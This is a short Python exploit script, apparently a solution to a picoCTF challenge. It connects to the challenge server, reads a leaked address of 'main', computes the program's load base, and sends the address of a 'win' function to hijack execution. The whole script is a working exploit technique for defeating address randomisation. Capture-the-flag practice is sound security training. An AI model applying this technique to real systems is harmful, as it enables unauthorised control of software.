from pwn import *

elf = context.binary = ELF('./vuln')
#print(payload)
#p = process()
#p.interactive();
p = remote("rescued-float.picoctf.net", 54666)
p.recvuntil(b'main: ')
main = int(p.recvline(), 16)
print(main)
base = main - elf.sym['main']
print(base)
win = base + elf.sym['win']
print(win)
p.recvuntil(b'45: ')
p.sendline(hex(win).encode())
p.interactive()
print(p.clean().decode('latin-1'))
